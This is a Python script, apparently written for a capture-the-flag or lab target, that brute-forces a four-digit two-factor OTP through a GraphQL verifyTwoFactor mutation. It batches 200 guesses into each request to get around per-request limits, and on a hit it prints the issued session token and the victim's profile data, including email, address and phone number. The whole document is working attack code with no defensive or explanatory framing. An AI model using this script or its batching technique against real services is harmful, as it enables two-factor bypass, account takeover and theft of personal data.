import requests
import json

URL = "http://154.57.164.83:30204/graphql"
# copied from Burp Suite
HEADERS = {
    "Host": "154.57.164.83",
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Referer": "http://154.57.164.83:30204/profile",
    "Content-Type": "application/json",
    "Content-Length": "889",
    "Origin": "http://154.57.164.83:30204",
    "Connection": "keep-alive",
    "Priority": "u=4"
}

TOKEN = "2d8af660-3c98-40d3-9369-3125374bc2e9"
# number of queries in a request
BATCH_SIZE = 200
QUERY = """mutation GeneratedOperation($token: String!, $otp: String!) {
  verifyTwoFactor(token: $token, otp: $otp) {
    token
    user {
      id
      email
      firstName
      lastName
      username
      plan
      planStatus
      trialEndDate
      nextBillingDate
      dataUsage
      address
      phoneNumber
      twoFactorAuthEnabled
    }
  }
}"""

# we build the batch
def make_batch(start, end):
    """Array batching: list of separate operations"""
    batch = []
    for i in range(start, end):
        otp = str(i).zfill(4) # we keep the 4-digit format with leading zeros
        batch.append({
            "query": QUERY,
            "variables": {
                "token": TOKEN,
                "otp": otp
            }
        })
    return batch

for batch_start in range(0, 10000, BATCH_SIZE):
    batch_end = min(batch_start + BATCH_SIZE, 10000)
    payload = make_batch(batch_start, batch_end)

    resp = requests.post(URL, headers=HEADERS, json=payload, verify=False)
    
    try:
        data = resp.json()
    except Exception:
        print(f"Non-JSON response at batch {batch_start}-{batch_end}: {resp.text[:200]}")
        continue

    # check whether the response is an array
    if not isinstance(data, list):
        print(f"⚠️ Array batching not supported. Response: {str(data)[:200]}")
        break

    for idx, result in enumerate(data):
        otp_tried = str(batch_start + idx).zfill(4)

        # check whether the response has no errors and contains a token
        has_errors = bool(result.get("errors"))
        verify = result.get("data", {}).get("verifyTwoFactor")
        has_token = verify and verify.get("token")

        if not has_errors and has_token:
            print(f"\n✅ OTP found: {otp_tried}")
            print(f"Token: {verify['token']}")
            print(f"User: {json.dumps(verify['user'], indent=2)}")
            exit()

    print(f"Batch {batch_start}-{batch_end} completed, no match")

print("Scan completed, OTP not found.")
